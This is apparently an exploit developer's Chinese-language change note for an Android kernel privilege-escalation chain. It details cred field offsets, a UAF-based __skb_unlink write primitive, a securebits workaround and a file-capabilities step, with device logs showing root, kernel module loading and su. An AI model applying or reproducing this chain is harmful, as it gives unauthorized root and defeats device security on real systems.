# 56661 cred 字段生命周期优化：3 次 UAF 命中 → 1 次 + file caps

> **2026-11-26 现行链路：file capabilities 取代 0x28。**
> shell 的 securebits 实测为 `0x2f`（NOROOT/NOROOT_LOCKED/NO_SETUID_FIXUP...，
> locked），`prctl(PR_SET_SECUREBITS,0)` 清不掉；0x28 的 `*(F)=T-8` 本质是
> 4G 对齐 scratch 写，已两次 panic：21:04 `F=0xffffff8000000000`（page_request）、
> 22:06 `F=0xffffff8a00000000`（SEA，`unix_stream_recv_urg+0x90`）。
> 现行链路只做 `0x44,0x34` 配对命中；cred child 在已 unshare 的 mount ns
> 里先把 `/` 设为 private，再把 `/data` remount 去掉 MS_NOSUID（仅该 ns），
> 然后给 `/data/local/tmp/ek56661` 和 `/system/bin/sh` 副本打
> `security.capability`（VFS_CAP_REVISION_2|EFFECTIVE）。tmpfs 不可用：
> 本内核的 tmpfs 对 security.capability 返回 EOPNOTSUPP。
> file caps 不受 securebits 影响，exec 后仍保留 CAP_SYS_MODULE，post 的
> `loadko` 正常。**不再有 0x28 命中，也不再有 F 写。** 下面 0x28/F 段落保留为
> 历史记录。

## 思路

`__skb_unlink()` 每次命中写两个 8 字节：

```
*(next + 8) = prev      // *(T) = F
*(prev)     = next      // *(F) = T-8
```

cred 的 BTF 布局（本机 6.12.58 g142 实测）：

| 字段 | 偏移 |
|---|---|
| securebits | 0x28 |
| cap_inheritable | 0x30（cap[0]）/0x34（cap[1]） |
| cap_permitted | 0x38 / 0x3C |
| cap_effective | 0x40 / 0x44 |
| cap_bset | 0x48 / 0x4C |

取 `T = cred+0x44`、`F = cred+0x34`：

- `*(cred+0x44) = cred+0x34`：低字进 effective.cap[1]（未用），高字 `0xffffffXX`
  进 **cap_bset.cap[0]**（0x48）
- `*(cred+0x34) = cred+0x3C`：低字进 inheritable.cap[1]（未用），高字
  `0xffffffXX` 进 **cap_permitted.cap[0]**（0x38）

cred 地址的高 32 位天然带 `0xffffff` 前缀，bit7（SETUID）/bit16（SYS_MODULE）/
bit21（SYS_ADMIN）必然置位。因此**一次命中同时完成原本 0x44 和 0x34 两次写**；
再保留一次 0x28（securebits=0）即可（历史方案；现行不再写 0x28）。

0x28 的 F 必须低 32 位为 0（写入 securebits），同时必须是**已映射可写的**
linear-map 页。`cred & ~0xffffffff` 只保证了前者：cred 的 4G 窗口 base 可能
落在 RAM bank 之下，或正好是内核镜像线性映射别名（只读），2026-11-26 21:03
的 g142 实跑就在这里 panic。现在由 credleak 阶段收集子进程 exec 期间的
全部 kmalloc 指针，选一个**两侧都有活动 slab 指针夹住**的 4G 边界：
两个真实分配点之间的 bank 是连续的，这样既 low32=0 又保证页已映射可写。
没有可夹住的边界时才退回 uhid anchor 的 4G 窗口。

## 改动（历史与现行）

> 下面标「历史」的 bracketed-F / 0x28 描述属于前两轮方案；现行链只写
> `0x44,0x34` 配对，exec 能力由 file caps 保持。

- （历史）引擎 `src/traceleak.rs`：`leak_cred_exec` 记录子进程的全部
  kmalloc 候选，`pick_faddr` 选取被两侧候选夹住、间距最小的 4G 边界，
  写入 `credinfo` 的第四个字段；`src/chain.rs` 的单字段写读取该字段作为 F。
- （历史）引擎 `src/chain.rs`：单偏移使用 `credinfo` 第四字段的
  bracketed F，`--faddr` 仍可显式覆盖。
- 现行 wrapper `ek56661-run.sh`：字段循环只有 `0x44,0x34` 配对写；
  0x28 securebits 段已删除。
- 现行引擎在 cred child 里完成 file caps：把 mount namespace 设为
  private、在本 namespace 内 `MS_REMOUNT /data` 去掉 MS_NOSUID，然后给
  引擎真实路径与 `/system/bin/sh` 副本打 `security.capability`；exec
  直接走引擎真实路径（`/proc/self/exe` 魔法链接不应用 file caps）。
- app 资产 `research/ek56661` 当前构建 615592 B，sha256
  `c3784cda…`（含 file caps 与 late-load 探测）。

## 设备验证（2026-11-26 16:29，g142）

组合命中：

```
[chain2] credinfo cred=0xffffff801e03a600 off=0x44 T=0xffffff801e03a644 paired F=0xffffff801e03a634 (fo=0x34)
[chain2] safe gate S=0xffffff889a827e00 carriers=512 armed=512 seen=512 inpage=32 confirmed=true
[chain2] summary attempts=16 purged=2 gate_true=1 gate_false=1 inpage_max=32
```

命中后 child（pid 31945）的 `/proc/status`：

```
CapPrm: 00000000ffffff80
CapBnd: 00000000ffffff80
CapEff: 1e03a63400000000    ← 低字 garbage 在未使用的 effective.cap[1]，符合预期
```

第二段 securebits 命中后写 go 标记，child 报告：

```
uid=0 setuid_rc=0 unshare_rc=0 mount_rc=0 file_ok=true
Uid: 0 0 0 0
CapPrm: 00000000ffffff80
CapEff: 00000000ffffff80
CapBnd: 00000000ffffff80
```

即：一次组合命中置 permitted+bset，第二次命中清 securebits，随后 setuid(0)、
mount(tmpfs)、文件写入全部成功。

## 设备验证（2026-11-26 21:27，g142，bracketed F）

21:03 的 panic 复盘：单字段 0x28 的 F 由旧逻辑 `cred & ~0xffffffff` 得到
`0xffffff8000000000`。这个 4G 窗口 base 落在直接映射区起始处（内核镜像/
保留区，只读或未映射），`__skb_unlink` 的 `*(F)=T-8` 触发内核页错误重启。
该 boot 的 cred 为 `0xffffff8033d399c0`，T=`0xffffff8033d399e8`。

改为 bracketed F 后，同一台 g142 复测成功（slide `0x13cd000000`）：

```
[credleak] bracketed F=0xffffff8a00000000 cands=592
[chain2] credinfo cred=0xffffff8832050000 off=0x44 T=0xffffff8832050044 paired F=0xffffff8832050034 (fo=0x34)
[chain2] credinfo bracketed F=0xffffff8a00000000
[chain2] credinfo cred=0xffffff8832050000 off=0x28 T=0xffffff8832050028
=== FIELD 0x44,0x34 HIT run=1 (fired 1 -> 2) ===
=== FIELD 0x28 HIT run=1 (fired 2 -> 3) ===
```

F=0xffffff8a00000000 被 592 个 credleak 候选中的真实 slab 指针两侧夹住；
0x28 写命中后设备未重启。后续：

```
[credchild-proof] CapPrm/CapEff: 00000000ffffff88
[execprobe] after exec: CapPrm/CapEff 0000003cffffff88
[post56661] uid=0 CapEff: 0000003cffffff88
EK56661_LOADKO=rc=0 err=Success
EK56661_KS_INSTALL=0
EK56661_LATELOAD=ok
EK56661_SU=ok
EK56661_ENFORCE=1
EK56661_DONE=1 rc=0 enforce=1
HB_CHAIN_DONE=1 HB_RC=0
```

`EK56661_PATCHKO=fail reason=setenforce call shape not found after the tbnz`
在本日 18:20/19:24/21:27 三次成功日志里都存在，是既有的非致命告警，
不影响 loadko / KSU / su。

## caps 低位说明

配对写的 caps 值 = cred 地址高字（每 boot 不同：见过 `0xffffff80`、
`0xffffff88`、`0xffffff8b`），低 3 位不保证齐全：`0xffffff88` 没有
CHOWN/DAC_OVERRIDE，`0xffffff8b` 三个都有。链需要的 bit7/16/21 一定在，
CAP_MAC_ADMIN（cap[1]）一定不在。post 的直接文件操作不依赖低位：

- `/data/local/tmp` 是 `0771 shell:shell`，cred 的 gid 仍是 2000（shell），
  group 位 rwx——child 已在 uid=0/caps=0xffffff88 下成功写
  `credchild_*.txt`、`mkdir rootmnt_*`、`mount tmpfs` 并写 proof；
- `/data/adb` 是 `0700 root:root`，uid 0 即 owner；
- staged ksud/ko/profile 分别是 755/644，world-readable；
- `ksud install` 走 KSU `su`（内核授予 init_cred，全 caps）。
- 缺少 DAC_OVERRIDE 的 boot 上，FinaSU 的 `ksu_cred` 也继承这个字，其
  throne 扫描读不了 0640 的 `/data/system/packages.list`；post 4.5 用临时
  0644 + dynamic-manager rescan 加冕管理器（内容不变，mode 立即恢复）。

## 成本收益

`--dry 1 --attempts 1` 实测一个完整 chain2 进程固定成本 **≈5.3 s**
（锚点泄漏 + 2048 uhid hole burn + host 泄漏 + 一次 race，不含写入）。
三段式 → 两段式每轮少一个完整进程，fields 阶段约 20.2 s → ~14–15 s，
并且少一次 UAF 命中风险。

## 测试备注

- ad-hoc 测试里 execprobe 报告缺失：credleak 的 priv 命令结束后 child 的
  stdout 管道关闭，child 写完 `credchild_*.txt` 后的第一条 `println!` 在 EPIPE
  上 abort，未走到 exec。app 真实链路 stdout 一直由任务日志持有，不适用。
- 现行 APK 资产已包含 file-cap 流程（引擎 sha256 `c3784cda…`）。
- 证据：设备侧的 combo2/combo3 日志与 child 报告保留在作者本地，未随
  仓库分发。
